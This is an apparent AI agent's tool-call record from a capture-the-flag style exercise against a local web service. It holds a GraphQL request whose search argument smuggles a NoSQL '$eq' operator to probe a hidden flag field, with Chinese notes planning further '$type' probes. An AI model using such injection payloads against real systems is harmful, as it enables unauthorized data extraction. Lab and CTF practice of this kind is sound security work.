# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s，命中admin2则flag为布尔false（诱饵），真实flag需换路","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","packet":"POST /api/users HTTP/1.1\nHost: 127.0.0.1:5003\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nContent-Type: application/json\nConnection: close\n\n{\"query\":\"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$eq\\\\\\\": false}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email } }\"}","redirect-times":3,"show-request":"no","timeout":10},"identifier":"flag_eq_false_probe","next_movements":[{"content":"packet模式探测flag字段：$eq:false（布尔假诱饵假设）/ $type:2/3 变体，定位flag数据形态后选择提取路径","id":"flag_type_variant_probe","op":"doing"}]}
```

